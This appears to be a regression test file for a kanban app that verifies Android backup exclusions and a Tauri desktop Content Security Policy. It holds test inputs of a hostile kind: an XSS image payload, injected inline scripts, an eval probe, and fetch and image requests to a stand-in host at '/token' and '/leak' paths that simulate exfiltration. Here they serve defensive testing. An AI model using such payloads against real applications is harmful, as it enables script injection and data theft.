"""Regression checks for device backup exclusions and local Desktop CSP."""

import functools
import http.server
import json
from pathlib import Path
import threading
import unittest
import xml.etree.ElementTree as ET

from playwright.sync_api import expect, sync_playwright

ROOT = Path(__file__).resolve().parents[1]
ANDROID = ROOT / "maps-flexible-kanban-android/app/src/main"
DESKTOP = ROOT / "maps-flexible-kanban-desktop"
DOMAINS = {
    "root",
    "file",
    "database",
    "sharedpref",
    "external",
    "device_root",
    "device_file",
    "device_database",
    "device_sharedpref",
}


class BackupTests(unittest.TestCase):
    def test_manifest_disables_backup_and_links_both_rule_formats(self):
        app = ET.parse(ANDROID / "AndroidManifest.xml").getroot().find("application")
        ns = "{http://schemas.android.com/apk/res/android}"
        self.assertEqual(app.get(ns + "allowBackup"), "false")
        self.assertEqual(app.get(ns + "fullBackupContent"), "@xml/backup_rules")
        self.assertEqual(app.get(ns + "dataExtractionRules"), "@xml/data_extraction_rules")

    def check_exclusions(self, rule):
        # Include future files, not only today's known password / cookie names.
        excluded = {(node.get("domain"), node.get("path")) for node in rule.findall("exclude")}
        self.assertFalse(rule.findall("include"))
        for domain in DOMAINS:
            with self.subTest(domain=domain):
                self.assertIn((domain, "."), excluded)

    def test_legacy_backup_excludes_all_storage_domains(self):
        self.check_exclusions(ET.parse(ANDROID / "res/xml/backup_rules.xml").getroot())

    def test_cloud_backup_excludes_all_storage_domains(self):
        rules = ET.parse(ANDROID / "res/xml/data_extraction_rules.xml").getroot()
        self.check_exclusions(rules.find("cloud-backup"))

    def test_device_transfer_excludes_all_storage_domains(self):
        rules = ET.parse(ANDROID / "res/xml/data_extraction_rules.xml").getroot()
        self.check_exclusions(rules.find("device-transfer"))


class DesktopCspTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.config = json.loads((DESKTOP / "src-tauri/tauri.conf.json").read_text())
        cls.policy = "; ".join(
            key + " " + value for key, value in cls.config["app"]["security"]["csp"].items()
        )
        if not (DESKTOP / "dist/index.html").is_file():
            raise RuntimeError("Run npm run build in Desktop before this test")

        class Handler(http.server.SimpleHTTPRequestHandler):
            def do_GET(self):
                if self.path == "/csp-eval-probe.js":
                    self.send_response(200)
                    self.send_header("Content-Type", "text/javascript")
                    self.end_headers()
                    self.wfile.write(
                        b"try { (0,eval)('window.evaluated=true'); } catch (_) {} window.probeDone=true;"
                    )
                    return
                super().do_GET()

            def end_headers(self):
                self.send_header("Content-Security-Policy", cls.policy)
                super().end_headers()

            def log_message(self, *_args):
                pass

        cls.server = http.server.ThreadingHTTPServer(
            ("127.0.0.1", 0), functools.partial(Handler, directory=str(DESKTOP / "dist"))
        )
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()
        cls.playwright = sync_playwright().start()
        cls.browser = cls.playwright.chromium.launch()

    @classmethod
    def tearDownClass(cls):
        cls.browser.close()
        cls.playwright.stop()
        cls.server.shutdown()
        cls.server.server_close()
        cls.thread.join()

    def setUp(self):
        self.page = self.browser.new_page()
        self.page.add_init_script("""
            window.violations = [];
            document.addEventListener('securitypolicyviolation', e =>
                window.violations.push(e.effectiveDirective));
            window.calls = [];
            window.__TAURI_INTERNALS__ = {invoke: async (cmd, args) => {
                window.calls.push({cmd, args});
                if (cmd === 'get_config') return {homeUrl:'https://board.example/',
                    appId:'', pageId:'', appName:'', openBoard:true};
                if (cmd === 'open_board') return {ok:true,title:'已打开看板',detail:''};
            }};
        """)
        self.page.goto(f"http://127.0.0.1:{self.server.server_port}/")
        expect(self.page.get_by_placeholder("http://127.0.0.1/")).to_have_value(
            "https://board.example/"
        )

    def tearDown(self):
        self.page.close()

    def test_titlebar_loads_under_desktop_csp(self):
        self.page.goto(f"http://127.0.0.1:{self.server.server_port}/titlebar.html")
        buttons = self.page.get_by_role("button")
        expect(buttons).to_have_count(6)
        for width in (420, 481, 820, 1440):
            self.page.set_viewport_size({"width": width, "height": 40})
            self.assertTrue(self.page.evaluate("document.body.scrollWidth === innerWidth"))
            for button in buttons.all():
                expect(button).to_be_in_viewport(ratio=1)
        self.page.evaluate("window.setMaximized(true)")
        expect(self.page.get_by_role("button", name="还原")).to_be_visible()
        self.assertEqual(self.page.evaluate("window.violations"), [])

    def test_settings_render_and_commands_remain_usable(self):
        field = self.page.get_by_placeholder("http://127.0.0.1/")
        field.fill("https://another.example/")
        self.page.get_by_role("button", name="保存配置", exact=True).click()
        expect(self.page.get_by_text("配置已保存", exact=True)).to_be_visible()
        self.page.get_by_role("button", name="打开看板", exact=True).click()
        expect(self.page.get_by_text("已打开看板", exact=True)).to_be_visible()
        calls = self.page.evaluate("window.calls")
        self.assertEqual(calls[-2]["args"]["config"]["homeUrl"], "https://another.example/")
        self.assertEqual(calls[-1]["cmd"], "open_board")
        self.assertEqual(self.page.evaluate("window.violations"), [])
        self.assertEqual(
            self.page.locator(".wrap").evaluate("e => getComputedStyle(e).maxWidth"), "520px"
        )

    def test_inline_script_and_eval_are_blocked(self):
        self.page.evaluate("""() => {
            const s = document.createElement('script');
            s.textContent = 'window.injected = true'; document.body.append(s);
            const probe = document.createElement('script');
            probe.src = '/csp-eval-probe.js'; document.body.append(probe);
        }""")
        self.page.wait_for_function("window.violations.includes('script-src-elem')")
        self.page.wait_for_function("window.probeDone === true")
        self.assertFalse(self.page.evaluate("Boolean(window.injected || window.evaluated)"))

    def test_remote_resources_frames_and_exfiltration_are_blocked(self):
        self.page.evaluate("""async () => {
            const s = document.createElement('script'); s.src = 'https://blocked.invalid/x.js';
            document.body.append(s);
            const f = document.createElement('iframe'); f.src = 'https://blocked.invalid/';
            document.body.append(f);
            const i = new Image(); i.src = 'https://blocked.invalid/leak';
            try { await fetch('https://blocked.invalid/token'); } catch (_) {}
        }""")
        self.page.wait_for_function(
            "window.violations.includes('connect-src') && "
            "window.violations.includes('frame-src') && "
            "window.violations.includes('img-src')"
        )
        self.assertIn("script-src-elem", self.page.evaluate("window.violations"))

    def test_ipc_network_endpoint_is_allowed(self):
        self.page.route(
            "http://ipc.localhost/**",
            lambda route: route.fulfill(
                status=200, body='{"ok":true}', headers={"Access-Control-Allow-Origin": "*"}
            ),
        )
        result = self.page.evaluate("async () => (await fetch('http://ipc.localhost/test')).json()")
        self.assertEqual(result, {"ok": True})
        self.assertNotIn("connect-src", self.page.evaluate("window.violations"))

    def test_status_page_hashes_allow_render_but_block_injected_script(self):
        payload = {
            "mode": "error",
            "tone": "down",
            "code": "503",
            "title": "连接失败",
            "detail": "<img src=x onerror=alert(1)>",
            "url": "https://board.example/",
        }
        html = (
            (DESKTOP / "src-tauri/assets/status.html")
            .read_text()
            .replace("__PAYLOAD__", json.dumps(payload, ensure_ascii=False).replace("<", "\\u003c"))
        )
        # Real data URL path, independent of the bundled settings CSP header.
        from urllib.parse import quote

        self.page.goto("data:text/html;charset=utf-8," + quote(html))
        expect(self.page.locator("#title")).to_have_text("连接失败")
        expect(self.page.locator("#detail")).to_have_text(payload["detail"])
        self.assertEqual(self.page.locator("#detail img").count(), 0)
        self.assertEqual(
            self.page.locator(".card").evaluate("e => getComputedStyle(e).borderRadius"), "20px"
        )
        self.assertEqual(self.page.evaluate("window.violations"), [])
        self.page.evaluate("""() => {const s=document.createElement('script');
            s.textContent='window.injected=true';document.body.append(s);} """)
        self.page.wait_for_function("window.violations.includes('script-src-elem')")
        self.assertFalse(self.page.evaluate("Boolean(window.injected)"))
        self.assertEqual(
            self.page.get_by_text("重试", exact=True).get_attribute("href"),
            "https://desktop.kanban.local/retry",
        )

    def test_development_relaxations_do_not_leak_into_production(self):
        security = self.config["app"]["security"]
        self.assertEqual(security["devCsp"]["script-src"], "'self'")
        self.assertIn("ws:", security["devCsp"]["connect-src"].split())
        self.assertNotIn("ws:", security["csp"]["connect-src"].split())
        self.assertNotIn("'unsafe-inline'", security["csp"]["style-src"])

    def test_remote_capabilities_are_not_granted(self):
        for path in (DESKTOP / "src-tauri/capabilities").glob("*.json"):
            capability = json.loads(path.read_text())
            self.assertFalse(capability.get("remote"), path)
            self.assertEqual(capability["windows"], ["main"])
        security = self.config["app"]["security"]
        self.assertFalse(security.get("dangerousDisableAssetCspModification", False))
        self.assertNotIn("'unsafe-inline'", self.policy)
        self.assertNotIn("'unsafe-eval'", self.policy)


if __name__ == "__main__":
    unittest.main()
